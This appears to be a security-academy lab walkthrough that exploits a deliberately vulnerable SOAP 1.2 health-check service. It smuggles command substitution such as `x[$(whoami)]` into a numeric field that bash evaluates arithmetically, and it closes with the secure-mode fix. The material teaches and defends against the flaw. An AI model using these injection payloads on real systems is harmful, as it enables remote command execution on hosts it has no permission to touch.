# Walkthrough — Legacy agent service: a SOAP 1.2 threshold that bash evaluates

**Account:** `marcus.chen` (Operator) · **API:** SOAP 1.2, `http://127.0.0.1:8480/soap/ServiceHealth?wsdl` ·
**Worker:** `health-agent-01` (Debian, `bash scripts/restart-check.sh` started with an argument list)

## 1. Get a key and read the WSDL

1. Sign in to NexaOps as `marcus.chen`, open **Developers** and copy your API key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   curl -s "$NX/soap/ServiceHealth?wsdl"
   ```

2. The WSDL has two operations in the namespace `urn:nexaops:agent:health:v1`: `ListWatchedServices` and
   `CheckRestarts(serviceName, maxRestarts)`. `maxRestarts` is declared `xsd:int`. The binding is
   `soap12:binding`: the service speaks **SOAP 1.2**.

## 2. Find out what SOAP 1.2 changes

3. A SOAP 1.1 request (`text/xml`, a `SOAPAction` header, the `http://schemas.xmlsoap.org/soap/envelope/`
   envelope) is answered with a `VersionMismatch` fault: `ServiceHealth accepts SOAP 1.2 only.`
4. SOAP 1.2 uses the envelope namespace `http://www.w3.org/2003/05/soap-envelope`, the content type
   `application/soap+xml`, and carries the action as a parameter of that content type. Save this as `check.xml`:

   ```xml
   <s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope" xmlns:h="urn:nexaops:agent:health:v1"
       xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
     <s:Header><wsse:Security><wsse:UsernameToken>
       <wsse:Username>marcus.chen</wsse:Username><wsse:Password>nxo_live_...</wsse:Password>
     </wsse:UsernameToken></wsse:Security></s:Header>
     <s:Body><h:CheckRestarts><serviceName>rabbitmq-server</serviceName><maxRestarts>2</maxRestarts></h:CheckRestarts></s:Body>
   </s:Envelope>
   ```

   ```bash
   curl -s "$NX/soap/ServiceHealth" --data-binary @check.xml \
     -H 'Content-Type: application/soap+xml; charset=utf-8; action="urn:nexaops:agent:health:v1/CheckRestarts"'
   ```

   The reply says `<status>ALERT</status>` and `<output><item>ALERT rabbitmq-server: 4 restarts in the last
   hour (allowed: 2)</item></output>`. `ListWatchedServices` (action `…/ListWatchedServices`, body
   `<h:ListWatchedServices/>`) lists the other service names.

## 3. Probe the threshold

5. The WSDL says `xsd:int`, but `<maxRestarts>abc</maxRestarts>` is accepted: nothing enforces the type.
6. `<maxRestarts>3; whoami</maxRestarts>` does **not** run `whoami`. `<output>` shows a bash error instead
   (and then `OK …`, because the failed comparison counts as false):
   `scripts/restart-check.sh: line 7: [[: 3; whoami: syntax error: invalid arithmetic operator (error token is "; whoami")`.
   Two things follow: the value reaches the agent as **one argument**, not as a command line (`;` is not a
   separator here), and a **bash** script uses it as a **number** in `[[ … -gt … ]]`.

## 4. Use bash's arithmetic evaluation

7. In bash, both operands of `-gt` inside `[[ ]]` are arithmetic expressions. An arithmetic expression may name
   an array element, and bash expands the subscript before it evaluates anything — parameter expansion and
   command substitution included. Confirm it with `id`, whose output bash then reports as a bad expression:

   ```xml
   <h:CheckRestarts><serviceName>rabbitmq-server</serviceName><maxRestarts>x[$(id)]</maxRestarts></h:CheckRestarts>
   ```

   `<output>` holds `…: uid=10001(svc-agent) gid=10001(svc-agent) groups=10001(svc-agent): syntax error in
   expression (error token is "(svc-agent) gid=10001(svc-agent) groups=10001(svc-agent)")`: `id` ran.

## 5. Execute the objective

8. ```xml
   <h:CheckRestarts><serviceName>rabbitmq-server</serviceName><maxRestarts>x[$(whoami)]</maxRestarts></h:CheckRestarts>
   ```

   `whoami` runs inside the comparison (the subscript `svc-agent` then evaluates to 0, so the reply is an
   `ALERT`). `` x[`whoami`] `` works too, and `x[$(whoami >&2)]` also prints `svc-agent` in `<output>`.

The same request as raw HTTP:

```http
POST /soap/ServiceHealth HTTP/1.1
Host: 127.0.0.1:8480
Content-Type: application/soap+xml; charset=utf-8; action="urn:nexaops:agent:health:v1/CheckRestarts"

<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope" xmlns:h="urn:nexaops:agent:health:v1" xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"><s:Header><wsse:Security><wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username><wsse:Password>nxo_live_...</wsse:Password></wsse:UsernameToken></wsse:Security></s:Header><s:Body><h:CheckRestarts><serviceName>rabbitmq-server</serviceName><maxRestarts>x[$(whoami)]</maxRestarts></h:CheckRestarts></s:Body></s:Envelope>
```

## Why it only works here

The agent's check script is bash. In dash (`/bin/sh` on Debian) the equivalent `[ "$count" -gt "$max" ]` only
accepts integers and answers `[: Illegal number: x[$(whoami)]`; nothing runs. In bash, `[[ ]]`, `(( ))`,
`$(( ))`, `let` and `declare -i` all evaluate their operands this way, and ksh does too. This is a property of
the shell that runs the script, not of how the program was started: the argument list kept the value away from
command-line parsing, but not from the script's own arithmetic.

## How completion is detected

`whoami` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks
the lab solved when `health-agent-01` reports a `whoami` execution inside a `health.restarts` operation (a
CheckRestarts call) in vulnerable mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `<maxRestarts>2</maxRestarts>` still reports the ALERT for `rabbitmq-server`.
3. `x[$(whoami)]` now gets a `soap:Sender` fault: `maxRestarts must be a whole number from 0 to 9999.`

## Why the fix works

```python
if not re.fullmatch(r"[0-9]{1,4}", limit):              # digits only, before any arithmetic
    raise UserError("maxRestarts must be a whole number from 0 to 9999.")
status = "ALERT" if count > int(limit) else "OK"        # compared in Python, no shell arithmetic
```

A number is only safe once it has been checked to be a number. Validating at the boundary — or letting the
SOAP layer enforce `xsd:int` — keeps request data out of every arithmetic context.
